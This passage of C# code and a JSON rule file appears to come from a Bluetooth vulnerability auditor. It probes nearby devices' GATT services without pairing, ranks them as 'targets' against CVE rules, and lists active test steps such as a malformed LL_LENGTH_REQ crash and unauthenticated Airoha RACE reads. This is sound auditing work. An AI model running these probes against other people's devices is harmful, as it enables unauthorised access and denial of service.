                        servicesResult = await enumTask;
                    }

                    if (servicesResult != null && servicesResult.Status == GattCommunicationStatus.Success)
                    {
                        Console.WriteLine($"  -> Enumerare servicii reușită la încercarea {serviceAttempt}.");
                        break;
                    }
                    else
                    {
                        Console.WriteLine($"  -> Enumerare servicii eșuată: {servicesResult?.Status.ToString() ?? "Timeout"}");
                    }
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"  -> Excepție la enumerare: {ex.Message}");
                }

                if (serviceAttempt < maxRetries)
                    await Task.Delay(2000);
            }

            if (servicesResult == null || servicesResult.Status != GattCommunicationStatus.Success)
            {
                record.Security.GattAccess = servicesResult?.Status.ToString() ?? "Unreachable";
                record.Security.AuditNotes.Add($"Enumerare servicii eșuată după {maxRetries} încercări");
                Console.WriteLine($"  -> Acces GATT esuat: {record.Security.GattAccess}");
                return;
            }

            record.Security.GattAccess = servicesResult.Status.ToString();
            record.Security.ExposedServices.Clear();

            foreach (var service in servicesResult.Services)
            {
                using (service)
                {
                    string uuidStr = service.Uuid.ToString();
                    record.Security.ExposedServices.Add(uuidStr);
                    Console.WriteLine($"  -> Serviciu GATT: {uuidStr}");

                    // Generic Access (0x1800) -> Device Name (0x2A00)
                    if (service.Uuid == GattServiceUuids.GenericAccess)
                    {
                        await ReadGenericAccessNameAsync(service, record);
                    }
                    // Device Information Service (0x180A) -> Firmware, Hardware, Manufacturer
                    else if (service.Uuid == GattServiceUuids.DeviceInformation)
                    {
                        await ReadDeviceInformationAsync(service, record.Hardware);
                    }
                    // ========================================================
                    // SONDĂ ACTIVĂ CONDUSĂ DE REGULI (vulnerabilities.json)
                    // Citește caracteristicile Read doar pe serviciile declarate
                    // în serviceUuidPrefixes; fără scrieri și fără forțare pairing.
                    // ========================================================
                    else
                    {
                        var rule = recon?.FindRuleForServiceUuid(uuidStr);
                        if (rule is null && recon is null &&
                            uuidStr.Contains("fe2c", StringComparison.OrdinalIgnoreCase))
                        {
                            rule = new VulnerabilityRule { Id = "WHISPERPAIR-GFPS" };
                        }

                        if (rule is not null)
                            await ProbeRuleServiceUnauthenticatedReadAsync(service, rule, record);
                    }
                }
            }
        }
    }

    private static async Task ReadGenericAccessNameAsync(GattDeviceService gapService, BluetoothDeviceRecord record)
    {
        var charsResult = await gapService.GetCharacteristicsForUuidAsync(
            GattCharacteristicUuids.GapDeviceName,
            BluetoothCacheMode.Uncached);

        if (charsResult.Status != GattCommunicationStatus.Success || charsResult.Characteristics.Count == 0)
            return;

        string? gattName = await ReadStringCharacteristicAsync(charsResult.Characteristics[0]);
        if (string.IsNullOrWhiteSpace(gattName))
            return;

        // Curățare centralizată a prefixului "LE-"
        gattName = NameHelper.CleanDeviceName(gattName);

        Console.WriteLine($"  -> Nume GATT (0x2A00): {gattName}");
        if (string.IsNullOrWhiteSpace(record.Name) ||
            string.Equals(record.Name, "(fara nume)", StringComparison.OrdinalIgnoreCase))
        {
            record.Name = gattName;
        }
    }

    private static async Task ReadDeviceInformationAsync(GattDeviceService disService, PassiveHardwareInfo hardware)
    {
        var charsResult = await disService.GetCharacteristicsAsync(BluetoothCacheMode.Uncached);
        if (charsResult.Status != GattCommunicationStatus.Success)
            return;

        foreach (var characteristic in charsResult.Characteristics)
        {
            string? value = await ReadStringCharacteristicAsync(characteristic);
            if (string.IsNullOrWhiteSpace(value))
                continue;

            if (characteristic.Uuid == GattCharacteristicUuids.FirmwareRevisionString)
                hardware.FirmwareRevision = value;
            else if (characteristic.Uuid == GattCharacteristicUuids.HardwareRevisionString)
                hardware.HardwareRevision = value;
            else if (characteristic.Uuid == GattCharacteristicUuids.ManufacturerNameString)
                hardware.GattManufacturerName = value;
        }
    }

    /// <summary>
    /// SONDĂ ACTIVĂ GHIDATĂ DE REGULĂ
    /// Testează citirea caracteristicilor Read ale unui serviciu declarat în
    /// vulnerabilities.json, fără pairing/bonding, și păstrează valoarea citită
    /// ca dovadă (sau statusul de protecție în cazul modului „patchat”).
    /// </summary>
    private static async Task ProbeRuleServiceUnauthenticatedReadAsync(
        GattDeviceService service, VulnerabilityRule rule, BluetoothDeviceRecord record)
    {
        string serviceUuid = service.Uuid.ToString();
        Console.WriteLine($"  -> [!] Serviciu din regula {rule.Id} ({serviceUuid}): se testează citirea neautentificată...");

        var charsResult = await service.GetCharacteristicsAsync(BluetoothCacheMode.Uncached);
        if (charsResult.Status != GattCommunicationStatus.Success)
        {
            Console.WriteLine($"  -> Nu s-au putut enumera caracteristicile: {charsResult.Status}");
            record.Security.AuditNotes.Add($"{rule.Id}: enumerare caracteristici eșuată ({charsResult.Status})");
            record.Security.UnauthenticatedReads.Add(new GattReadEvidence
            {
                ServiceUuid = serviceUuid,
                RuleId = rule.Id,
                Status = charsResult.Status.ToString(),
                Protected = true
            });
            return;
        }

        bool unauthenticatedReadSuccess = false;
        string? successfulCharUuid = null;
        string? successfulValue = null;
        string? successfulValueHex = null;
        int readChars = 0;

        foreach (var ch in charsResult.Characteristics)
        {
            if (!ch.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Read))
                continue;

            readChars++;
            try
            {
                var readResult = await ch.ReadValueAsync(BluetoothCacheMode.Uncached);
                string status = readResult.Status.ToString();
                bool ok = readResult.Status == GattCommunicationStatus.Success;
                string? value = null;
                string? valueHex = null;

                if (ok && readResult.Value != null)
                {
                    byte[] data = readResult.Value.ToArray();
                    if (data.Length > 128)
                        data = data.Take(128).ToArray(); // limită dimensiunea dovezii afișate
                    valueHex = Convert.ToHexString(data);
                    string text = Encoding.UTF8.GetString(data).TrimEnd('\0').Trim();
                    if (text.All(c => (c >= 0x20 && c <= 0x7E) || c == '\r' || c == '\n'))
                        value = text;
                }

                record.Security.UnauthenticatedReads.Add(new GattReadEvidence
                {
                    ServiceUuid = serviceUuid,
                    CharacteristicUuid = ch.Uuid.ToString(),
                    RuleId = rule.Id,
                    Status = status,
                    Protected = !ok,
                    Value = value,
                    ValueHex = valueHex
                });

                if (ok)
                {
                    unauthenticatedReadSuccess = true;
                    successfulCharUuid = ch.Uuid.ToString();
                    successfulValue = value;
                    successfulValueHex = valueHex;
                    Console.WriteLine($"  -> [!] SUCCES: Citire neautentificată pe {ch.Uuid}"
                                      + (value != null ? $" | Valoare: \"{value}\"" : "")
                                      + (valueHex != null ? $" (hex: {valueHex})" : ""));
                    break;
                }
                else
                {
                    Console.WriteLine($"  -> Protejat/refuzat pe {ch.Uuid}: {status}");
                }
            }
            catch (Exception ex)
            {
                string status = string.IsNullOrWhiteSpace(ex.Message)
                    ? ex.GetType().Name
                    : $"{ex.GetType().Name}: {ex.Message}";
                record.Security.UnauthenticatedReads.Add(new GattReadEvidence
                {
                    ServiceUuid = serviceUuid,
                    CharacteristicUuid = ch.Uuid.ToString(),
                    RuleId = rule.Id,
                    Status = status,
                    Protected = true
                });
                Console.WriteLine($"  -> Excepție la citirea {ch.Uuid}: {status}");
            }
        }

        if (readChars == 0)
            Console.WriteLine($"  -> Serviciul {serviceUuid} nu expune caracteristici cu proprietatea Read.");

        if (unauthenticatedReadSuccess && !record.Security.IsPaired)
        {
            string proof = successfulValue != null
                ? $"valoare \"{successfulValue}\""
                : $"hex {successfulValueHex}";
            record.Security.AuditNotes.Add(
                $"CRITIC [{rule.Id}]: Citire neautentificată reușită pe {serviceUuid} / {successfulCharUuid} ({proof}), fără pairing/bonding.");
            if (string.Equals(rule.Id, "WHISPERPAIR-GFPS", StringComparison.OrdinalIgnoreCase))
            {
                // FLAG pentru ReconEngine: confirmare activă pe serviciul Fast Pair
                record.Security.FastPairUnauthenticatedReadConfirmed = true;
                record.Security.AuditNotes.Add(
                    "Dispozitivul este un candidat puternic pentru WhisperPair (CVE-2025-36911).");
            }
        }
        else if (unauthenticatedReadSuccess && record.Security.IsPaired)
        {
            record.Security.AuditNotes.Add(
                $"INFO [{rule.Id}]: Serviciu {serviceUuid} accesibil, dar dispozitivul este deja împerecheat (protejat prin bonding).");
        }
        else if (readChars > 0)
        {
            record.Security.AuditNotes.Add(
                $"INFO [{rule.Id}]: Serviciu {serviceUuid} prezent, dar citirea caracteristicilor necesită autentificare.");
        }
    }

    private static async Task<string?> ReadStringCharacteristicAsync(GattCharacteristic characteristic)
    {
        if (!characteristic.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Read))
            return null;

        var readResult = await characteristic.ReadValueAsync(BluetoothCacheMode.Uncached);
        if (readResult.Status != GattCommunicationStatus.Success || readResult.Value == null)
            return null;

        byte[] data = readResult.Value.ToArray();
        return Encoding.UTF8.GetString(data).TrimEnd('\0').Trim();
    }
}
```

"\alpha01\Analysis\ReconEngine.cs"
```csharp
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text.Json;
using System.Text.Json.Serialization;
using System.Text.RegularExpressions;

namespace BluetoothAuditor;

[JsonConverter(typeof(JsonStringEnumConverter))]
public enum TriageConfidence
{
    NeevaluabilFaraTestActiv,
    Candidat,
    Probabil
}

public class VulnerabilityHypothesis
{
    public string RuleId { get; set; } = string.Empty;
    public string Cve { get; set; } = string.Empty;
    public string Name { get; set; } = string.Empty;
    public string Category { get; set; } = string.Empty;
    public TriageConfidence Confidence { get; set; }
    public List<string> MatchedSignals { get; set; } = new();
    public string EvidenceRequiredForActive { get; set; } = string.Empty;
    public string Remediation { get; set; } = string.Empty;
}

public class BluetoothTarget
{
    public string MacAddress { get; set; } = string.Empty;
    public string Name { get; set; } = string.Empty;
    public string Transport { get; set; } = string.Empty;
    public string AddressKind { get; set; } = string.Empty;
    public int? Rssi { get; set; }
    public bool IsConnectable { get; set; }
    public bool IsPaired { get; set; }
    public string Vendor { get; set; } = string.Empty;
    public string? ChipsetVendor { get; set; }
    public string? LmpVersion { get; set; }
    public string? FirmwareRevision { get; set; }
    public List<string> ServiceUuids { get; set; } = new();
    public List<VulnerabilityHypothesis> Hypotheses { get; set; } = new();

    public int TriagePriority => Hypotheses.Count == 0
        ? 0
        : Hypotheses.Max(h => h.Confidence switch
        {
            TriageConfidence.Probabil => 3,
            TriageConfidence.Candidat => 2,
            TriageConfidence.NeevaluabilFaraTestActiv => 1,
            _ => 0
        });
}

public class VulnerabilityRule
{
    public string Id { get; set; } = string.Empty;
    public string Cve { get; set; } = string.Empty;
    public string Name { get; set; } = string.Empty;
    public string Category { get; set; } = string.Empty;
    public TriageConfidence DefaultConfidence { get; set; } = TriageConfidence.Candidat;
    public TriageConfidence ElevatedConfidence { get; set; } = TriageConfidence.Probabil;
    public RuleSignals Signals { get; set; } = new();
    public string EvidenceRequiredForActive { get; set; } = string.Empty;
    public string Remediation { get; set; } = string.Empty;
}

public class RuleSignals
{
    public List<string> ServiceUuidPrefixes { get; set; } = new();
    public List<int> CompanyIds { get; set; } = new();
    public List<string> VendorKeywords { get; set; } = new();
    public List<string> NamePatterns { get; set; } = new();
    public string? VulnerableFirmwareRegex { get; set; }
    public int? MaxLmpVersion { get; set; }
    public bool CheckOpenGattWithoutPairing { get; set; }
    public bool CheckWeakProtectionLevel { get; set; }
}

public class ReconEngine
{
    // Modelele de nume de cel mult atatea caractere se potrivesc doar ca cuvinte intregi
    // ("Car" nu mai prinde "Carlos"); cele mai lungi se potrivesc ca prefix de cuvant ("nRF52" prinde "nRF52840").
    private const int ShortNamePatternLength = 4;
    private static readonly TimeSpan RegexTimeout = TimeSpan.FromMilliseconds(250);

    private readonly List<VulnerabilityRule> _rules;
    private readonly HashSet<string> _warnedRegex = new(StringComparer.Ordinal);

    public ReconEngine(List<VulnerabilityRule> rules)
    {
        _rules = rules ?? new List<VulnerabilityRule>();
    }

    public static ReconEngine LoadFromFile(string jsonPath)
    {
        if (!File.Exists(jsonPath))
        {
            Console.WriteLine($"[RECON] Fisierul de reguli {jsonPath} nu exista; triajul ruleaza fara reguli externe.");
            return new ReconEngine(new List<VulnerabilityRule>());
        }

        try
        {
            string json = File.ReadAllText(jsonPath);
            var options = new JsonSerializerOptions
            {
                PropertyNameCaseInsensitive = true,
                ReadCommentHandling = JsonCommentHandling.Skip,
                AllowTrailingCommas = true
            };
            var rules = JsonSerializer.Deserialize<List<VulnerabilityRule>>(json, options) ?? new List<VulnerabilityRule>();
            Console.WriteLine($"[RECON] Reguli incarcate: {rules.Count} din {Path.GetFileName(jsonPath)}");
            return new ReconEngine(rules);
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[RECON] Eroare la parsarea {jsonPath}: {ex.Message}");
            return new ReconEngine(new List<VulnerabilityRule>());
        }
    }

    /// <summary>
    /// Regula a cărei listă <c>serviceUuidPrefixes</c> acoperă un serviciu GATT.
    /// Folosită de ActiveGattProber pentru a decide ce servicii sunt sondate prin
    /// citire neautentificată: lista de servicii rămâne în vulnerabilities.json,
    /// nu hardcodată în cod. Se ignoră prefixe non-hex (ex. "FastPair_ModelID:").
    /// </summary>
    public VulnerabilityRule? FindRuleForServiceUuid(string serviceUuid)
    {
        if (string.IsNullOrWhiteSpace(serviceUuid))
            return null;

        return _rules.FirstOrDefault(rule =>
            (rule.Signals?.ServiceUuidPrefixes ?? new List<string>()).Any(prefix =>
                IsUuidPrefix(prefix) &&
                serviceUuid.Contains(prefix, StringComparison.OrdinalIgnoreCase)));
    }

    private static bool IsUuidPrefix(string prefix) =>
        !string.IsNullOrWhiteSpace(prefix) &&
        prefix.Length >= 4 &&
        prefix.All(c => Uri.IsHexDigit(c) || c == '-');

    public List<BluetoothTarget> BuildTargets(IEnumerable<BluetoothDeviceRecord> records)
    {
        var targets = new List<BluetoothTarget>();

        foreach (var rec in records)
        {
            targets.Add(EvaluateRecord(rec));
        }

        return targets
            .OrderByDescending(t => t.TriagePriority)
            .ThenByDescending(t => t.Rssi ?? -999)
            .ToList();
    }

    public BluetoothTarget EvaluateRecord(BluetoothDeviceRecord rec)
    {
        var allUuids = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        if (rec.Security?.ExposedServices != null)
            foreach (var u in rec.Security.ExposedServices) allUuids.Add(u);
        if (rec.Advertisement?.ServiceUuids != null)
            foreach (var u in rec.Advertisement.ServiceUuids) allUuids.Add(u);

        var target = new BluetoothTarget
        {
            MacAddress = rec.MacAddress,
            Name = string.IsNullOrWhiteSpace(rec.Name) ? "(fara nume)" : rec.Name,
            Transport = rec.Security?.ConnectionType ?? "Unknown",
            AddressKind = rec.Advertisement?.AddressKind ?? "Paired/Connected",
            Rssi = rec.Advertisement?.LastRssi,
            IsConnectable = rec.Advertisement?.Connectable ?? true,
            IsPaired = rec.Security?.IsPaired ?? false,
            Vendor = rec.Vendor,
            ChipsetVendor = rec.Chipset?.LmpManufacturerName,
            LmpVersion = rec.Chipset?.LmpVersion,
            FirmwareRevision = rec.Hardware?.FirmwareRevision,
            ServiceUuids = allUuids.OrderBy(u => u).ToList()
        };

        foreach (var rule in _rules)
        {
            var hypothesis = MatchRule(rec, allUuids, rule);
            if (hypothesis != null)
                target.Hypotheses.Add(hypothesis);
        }

        return target;
    }

    private VulnerabilityHypothesis? MatchRule(BluetoothDeviceRecord rec, HashSet<string> allUuids, VulnerabilityRule rule)
    {
        var sig = rule.Signals;
        if (sig == null) return null;

        var matched = new List<string>();
        bool strongSignal = false;
        bool weakSignal = false;

        if (sig.ServiceUuidPrefixes.Count > 0)
        {
            foreach (var prefix in sig.ServiceUuidPrefixes)
            {
                var hit = allUuids.FirstOrDefault(u => u.StartsWith(prefix, StringComparison.OrdinalIgnoreCase));
                if (hit != null)
                {
                    matched.Add($"Service UUID: {hit}");
                    strongSignal = true;
                }
            }
        }

// ============================================================
// VERIFICARE SPECIFICĂ PENTRU MODEL ID FAST PAIR (Semnal Puternic)
// Acesta este un semnal mult mai specific decât simplul UUID 0xFE2C
// ============================================================
var fastPairModelId = allUuids.FirstOrDefault(u =>
    u.StartsWith("FastPair_ModelID:", StringComparison.OrdinalIgnoreCase));
if (fastPairModelId != null &&
    (string.Equals(rule.Id, "WHISPERPAIR-GFPS", StringComparison.OrdinalIgnoreCase) ||
     sig.ServiceUuidPrefixes.Any(p => p.StartsWith("FastPair_ModelID:", StringComparison.OrdinalIgnoreCase))))
{
    matched.Add($"Google Fast Pair Model ID detectat: {fastPairModelId}");
    strongSignal = true; // Crește încrederea din Candidat în Probabil
}

        if (sig.CompanyIds.Count > 0)
        {
            foreach (int cid in sig.CompanyIds)
            {
                bool inLmp = rec.Chipset?.LmpManufacturerId == cid;
                bool inDevId = rec.Chipset?.DeviceIdSource == 1 && rec.Chipset?.DeviceIdVendorId == cid;

                // ID-uri brute (inregistrari noi) + fallback pe text pentru inregistrari vechi din devices_db.json.
                bool inAdv =
                    (rec.Advertisement?.CompanyIds?.Contains(cid) ?? false) ||
                    (rec.Advertisement?.Companies?.Any(c =>
                        c.Contains($"0x{cid:X4}", StringComparison.OrdinalIgnoreCase) ||
                        c.Contains($"ID {cid} ", StringComparison.OrdinalIgnoreCase)) ?? false);

                if (inLmp || inDevId || inAdv)
                {
                    matched.Add($"Company ID {cid} (0x{cid:X4})");
                    weakSignal = true;
                }
            }
        }

        if (sig.VendorKeywords.Count > 0)
        {
            var vendorSources = new[]
            {
                rec.Vendor,
                rec.Chipset?.LmpManufacturerName,
                rec.Chipset?.DeviceIdVendorName,
                rec.Hardware?.GattManufacturerName,
                rec.Advertisement?.Companies != null ? string.Join(" ", rec.Advertisement.Companies) : null
            };

            foreach (var kw in sig.VendorKeywords)
            {
                if (vendorSources.Any(src => !string.IsNullOrEmpty(src) &&
                                             src.Contains(kw, StringComparison.OrdinalIgnoreCase)))
                {
                    matched.Add($"Vendor/Chipset keyword: {kw}");
                    weakSignal = true;
                }
            }
        }

        if (sig.NamePatterns.Count > 0 && !string.IsNullOrWhiteSpace(rec.Name))
        {
            foreach (var pat in sig.NamePatterns)
            {
                if (NameMatches(rec.Name, pat))
                {
                    matched.Add($"Device Name pattern: '{pat}'");
                    strongSignal = true;
                }
            }
        }

        bool firmwareConfirmed = false;
        string? firmware = rec.Hardware?.FirmwareRevision;
        if (!string.IsNullOrEmpty(sig.VulnerableFirmwareRegex) && !string.IsNullOrEmpty(firmware))
        {
            bool? fwMatch = SafeIsMatch(firmware, sig.VulnerableFirmwareRegex);
            if (fwMatch == true)
            {
                matched.Add($"Firmware vulnerabil confirmat: {firmware}");
                firmwareConfirmed = true;
            }
            else if (fwMatch == false && matched.Count > 0)
            {
                return null;
            }
            // fwMatch == null: regex invalid -> verificarea de firmware este ignorata.
        }

        if (sig.MaxLmpVersion.HasValue && matched.Count > 0)
        {
            int? parsedLmp = ExtractLmpNumber(rec.Chipset?.LmpVersion);
            if (parsedLmp.HasValue && parsedLmp.Value > sig.MaxLmpVersion.Value)
                return null;
            if (parsedLmp.HasValue && rec.Chipset?.LmpVersion != null)
                matched.Add($"LMP compatibil cu regula ({rec.Chipset.LmpVersion})");
        }

        if (sig.CheckOpenGattWithoutPairing &&
            rec.Security != null &&
            !rec.Security.IsPaired &&
            rec.Security.GattAccess == "Success")
        {
            matched.Add("GATT accesibil (Success) fara pairing/bonding");
            strongSignal = true;
        }

        if (sig.CheckWeakProtectionLevel &&
            rec.Security != null &&
            rec.Security.IsPaired &&
            (rec.Security.ProtectionLevel == "None" || rec.Security.ProtectionLevel == "Encryption"))
        {
            matched.Add($"Nivel slab de protectie la asociere: {rec.Security.ProtectionLevel}");
            strongSignal = true;
        }

        // Dovada activă de la PoC-ul Key-based Pairing e suficientă ca semnal,
        // chiar dacă scanarea pasivă nu a văzut 0xFE2C / Model ID în acest run.
        bool whisperPairActiveConfirmed =
            string.Equals(rule.Id, "WHISPERPAIR-GFPS", StringComparison.OrdinalIgnoreCase) &&
            rec.Security?.WhisperPairActiveConfirmed == true;

        if (whisperPairActiveConfirmed)
            matched.Add("Confirmare activă WhisperPair: răspuns la Key-based Pairing (0xFE2C1234)");

        if (matched.Count == 0)
            return null;

        TriageConfidence confidence;

        // Logica standard de calcul al încrederii pe baza semnalelor
        if (firmwareConfirmed || (strongSignal && weakSignal))
            confidence = rule.ElevatedConfidence;
        else if (strongSignal)
            confidence = MaxConfidence(rule.DefaultConfidence, TriageConfidence.Candidat);
        else
            confidence = rule.DefaultConfidence;

        // ============================================================
        // RIDICARE ÎNCREDERE PE BAZA DOVEZII ACTIVE (nu pe Model ID)
        // Pentru WhisperPair, dacă sonda activă a confirmat citire neautentificată
        // pe 0xFE2C pe un dispozitiv neîmperecheat, ridicăm la Probabil.
        // Model ID-ul rămâne semnal puternic pentru triaj, dar nu pentru confirmare,
        // deoarece s-a dovedit instabil (valori diferite pe aceeași cască).
        // ============================================================
        if (string.Equals(rule.Id, "WHISPERPAIR-GFPS", StringComparison.OrdinalIgnoreCase) &&
            (rec.Security?.FastPairUnauthenticatedReadConfirmed == true || whisperPairActiveConfirmed))
        {
            confidence = TriageConfidence.Probabil;
        }

        return new VulnerabilityHypothesis
        {
            RuleId = rule.Id,
            Cve = rule.Cve,
            Name = rule.Name,
            Category = rule.Category,
            Confidence = confidence,
            MatchedSignals = matched.Distinct().ToList(),
            EvidenceRequiredForActive = rule.EvidenceRequiredForActive,
            Remediation = rule.Remediation
        };
    }

    private static TriageConfidence MaxConfidence(TriageConfidence a, TriageConfidence b) =>
        (TriageConfidence)Math.Max((int)a, (int)b);

    private static bool NameMatches(string name, string pattern)
    {
        string p = pattern?.Trim() ?? string.Empty;
        if (p.Length == 0) return false;

        string body = Regex.Escape(p);
        string regex = p.Length <= ShortNamePatternLength
            ? $@"(?<![A-Za-z0-9]){body}(?![A-Za-z0-9])"
            : $@"(?<![A-Za-z0-9]){body}";

        try
        {
            return Regex.IsMatch(name, regex, RegexOptions.IgnoreCase, TimeSpan.FromMilliseconds(100));
        }
        catch (RegexMatchTimeoutException)
        {
            return false;
        }
    }

    /// <summary>true/false = rezultat; null = regex invalid sau timeout (avertizat o singura data).</summary>
    private bool? SafeIsMatch(string input, string pattern)
    {
        try
        {
            return Regex.IsMatch(input, pattern, RegexOptions.IgnoreCase, RegexTimeout);
        }
        catch (Exception ex) when (ex is ArgumentException or RegexMatchTimeoutException)
        {
            if (_warnedRegex.Add(pattern))
                Console.WriteLine($"[RECON] Regex de firmware invalid/ignorat '{pattern}': {ex.Message}");
            return null;
        }
    }

    private static int? ExtractLmpNumber(string? lmpText)
    {
        if (string.IsNullOrWhiteSpace(lmpText)) return null;
        return lmpText switch
        {
            var s when s.Contains("4.0") => 6,
            var s when s.Contains("4.1") => 7,
            var s when s.Contains("4.2") => 8,
            var s when s.Contains("5.0") => 9,
            var s when s.Contains("5.1") => 10,
            var s when s.Contains("5.2") => 11,
            var s when s.Contains("5.3") => 12,
            var s when s.Contains("5.4") => 13,
            _ => int.TryParse(lmpText.Replace("LMP", "").Trim(), out int n) ? n : null
        };
    }

    public static void PrintTriageSummary(List<BluetoothTarget> targets)
    {
        var candidates = targets.Where(t => t.Hypotheses.Count > 0).ToList();

        Console.WriteLine();
        Console.WriteLine("=================================================================");
        Console.WriteLine($" REZULTAT TRIAJ PASIV (RECON): {candidates.Count} candidati din {targets.Count} dispozitive");
        Console.WriteLine("=================================================================");

        if (candidates.Count == 0)
        {
            Console.WriteLine("Niciun dispozitiv nu a declansat regulile din vulnerabilities.json.");
            return;
        }

        foreach (var t in candidates)
        {
            Console.WriteLine($"[TARGET] {t.Name} ({t.MacAddress}) | {t.Transport} | RSSI: {t.Rssi?.ToString() ?? "N/A"} dBm");
            foreach (var h in t.Hypotheses.OrderByDescending(x => x.Confidence))
            {
                Console.WriteLine($"   -> [{h.Confidence}] {h.Name} ({h.Cve})");
                Console.WriteLine($"      Semnale: {string.Join("; ", h.MatchedSignals)}");
                Console.WriteLine($"      Pas activ: {h.EvidenceRequiredForActive}");
            }
        }
        Console.WriteLine("=================================================================");
    }
}
```

"\alpha01\Analysis\vulnerabilities.json"
```json
[
  {
    "id": "WHISPERPAIR-GFPS",
    "cve": "CVE-2025-36911",
    "name": "WhisperPair (Google Fast Pair Pairing-State Bypass)",
    "category": "Authentication Bypass / Hijack",
    "defaultConfidence": "Candidat",
    "elevatedConfidence": "Probabil",
    "signals": {
      "serviceUuidPrefixes": [ "0000fe2c", "df21fe2c", "FastPair_ModelID:" ],
      "companyIds": [ 224 ],
      "vendorKeywords": [ "Google", "Sony", "JBL", "Jabra", "Marshall", "Soundcore", "OnePlus", "Redmi", "Nothing", "Logitech", "Philips" ],
      "namePatterns": []
    },
    "evidenceRequiredForActive": "Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.",
    "remediation": "Actualizare firmware la versiunea care validează starea discoverable/pairing mode înainte de a permite interacțiunea cu serviciile Fast Pair."
  },
  {
    "id": "AIROHA-RACE-2025",
    "cve": "CVE-2025-20700 / CVE-2025-20701 / CVE-2025-20702",
    "name": "Airoha RACE Protocol Unauthenticated Access",
    "category": "Information Disclosure / RCE",
    "defaultConfidence": "Candidat",
    "elevatedConfidence": "Probabil",
    "signals": {
      "serviceUuidPrefixes": [ "5052494d-2dab-0341-6972-6f6861424c45" ],
      "companyIds": [ 148 ],
      "vendorKeywords": [ "Airoha" ],
      "namePatterns": []
    },
    "evidenceRequiredForActive": "Interogare serviciu proprietar Airoha RACE (5052494D-...) si verificare comenzi FOTA/RAM read fara autentificare.",
    "remediation": "Actualizare SDK/firmware Airoha pentru dezactivarea sau autentificarea interfetei RACE peste BLE/RFCOMM."
  },
  {
    "id": "YAMAHA-SRB30A-UNAUTH",
    "cve": "CVE-2026-37100",
    "name": "Yamaha SR-B30A BLE Unauthenticated Control",
    "category": "Improper Authentication",
    "defaultConfidence": "Candidat",
    "elevatedConfidence": "Probabil",
    "signals": {
      "serviceUuidPrefixes": [],
      "companyIds": [ 597 ],
      "vendorKeywords": [ "Yamaha" ],
      "namePatterns": [ "SR-B30A", "SR-B" ],
      "vulnerableFirmwareRegex": "^2\\.40$"
    },
    "evidenceRequiredForActive": "Conectare BLE fara bonding (GattAccess=Success) si verificare acces la serviciile proprietare Sound Bar Remote.",
    "remediation": "Actualizare firmware soundbar peste versiunea 2.40 si activarea autentificarii pe link-ul BLE."
  },
  {
    "id": "REALTEK-RTL8762-DOS",
    "cve": "CVE-2025-44526",
    "name": "Realtek RTL8762EKF-EVB BLE SDK LL_Length_Req DoS",
    "category": "Denial of Service",
    "defaultConfidence": "NeevaluabilFaraTestActiv",
    "elevatedConfidence": "Candidat",
    "signals": {
      "serviceUuidPrefixes": [],
      "companyIds": [ 93 ],
      "vendorKeywords": [ "Realtek" ],
      "namePatterns": []
    },
    "evidenceRequiredForActive": "Identificare exacta a chipului RTL8762 si trimitere pachet LL_LENGTH_REQ malformat pe Link Layer (necesita dongle HCI/nRF52840).",
    "remediation": "Actualizare Realtek BLE SDK la versiunea cu validare a lungimii PDU la negocierea Data Length Extension."
  },
  {
    "id": "CYPRESS-PSOC4-BLE",
    "cve": "CVE-2025-44557",
    "name": "Cypress PSoC4 BLE Stack 3.66 Vulnerability",
    "category": "Protocol / Pairing Flaw",
    "defaultConfidence": "NeevaluabilFaraTestActiv",
    "elevatedConfidence": "Candidat",
    "signals": {
      "serviceUuidPrefixes": [],
      "companyIds": [ 305 ],
      "vendorKeywords": [ "Cypress", "Infineon" ],
      "namePatterns": [ "PSoC4", "PSoC" ]
    },
    "evidenceRequiredForActive": "Confirmare stiva BLE 3.66 si test activ de pairing SMP.",
    "remediation": "Upgrade la o versiune patch-uita a componentei Cypress/Infineon PSoC4 BLE."
  },
  {
    "id": "NORDIC-NRF-ACCESS-SE",
    "cve": "CVE-2025-9709 / CVE-2025-67841",
    "name": "Nordic nRF52810 Access Control / nRF54H20 IronSide SE",
    "category": "Access Control / Algorithmic Complexity",
    "defaultConfidence": "NeevaluabilFaraTestActiv",
    "elevatedConfidence": "Candidat",
    "signals": {
      "serviceUuidPrefixes": [],
      "companyIds": [ 89 ],
      "vendorKeywords": [ "Nordic" ],
      "namePatterns": [ "nRF52", "nRF54", "Zephyr" ]
    },
    "evidenceRequiredForActive": "Verificare versiune Zephyr/nRF Connect SDK prin caracteristici GATT sau interogare activa pe servicii expuse.",
    "remediation": "Actualizare nRF Connect SDK / Zephyr RTOS la ultimele patch-uri de securitate Nordic."
  },
  {
    "id": "PERFEKTBLUE-BLUESDK-IVI",
    "cve": "CVE-2024-45434 / CVE-2024-45431 / CVE-2024-45432 / CVE-2024-45433",
    "name": "PerfektBlue (OpenSynergy BlueSDK Automotive IVI)",
    "category": "RCE / Classic Stack",
    "defaultConfidence": "NeevaluabilFaraTestActiv",
    "elevatedConfidence": "Candidat",
    "signals": {
      "serviceUuidPrefixes": [ "0000111e", "0000110b", "0000112f" ],
      "companyIds": [],
      "vendorKeywords": [ "Harman", "Continental", "Aptiv", "Bosch", "Visteon", "Panasonic Automotive", "Alpine" ],
      "namePatterns": [ "IVI", "MBUX", "Sync", "Uconnect", "Car", "Auto", "Infotainment", "MyCar", "VW", "Audi", "BMW", "Skoda", "Renault" ]
    },
    "evidenceRequiredForActive": "Classic Inquiry + SDP dump (verificare profiluri HFP/AVRCP/PBAP si comportament L2CAP/RFCOMM).",
    "remediation": "Aplicare patch OEM pentru stiva OpenSynergy BlueSDK din unitatea infotainment."
  },
  {
    "id": "SWEYNTOOTH-LEGACY-BLE",
    "cve": "CVE-2019-16336 / SweynTooth",
    "name": "SweynTooth BLE Link Layer & SMP Crashes / Bypass",
    "category": "DoS / Security Bypass",
    "defaultConfidence": "NeevaluabilFaraTestActiv",
    "elevatedConfidence": "Candidat",
    "signals": {
      "serviceUuidPrefixes": [],
      "companyIds": [ 13, 37, 48, 205, 210, 305, 529 ],
      "vendorKeywords": [ "Texas Instruments", "NXP", "Dialog", "Microchip", "STMicroelectronics", "Telink", "Cypress" ],
      "maxLmpVersion": 9,
      "namePatterns": []
    },
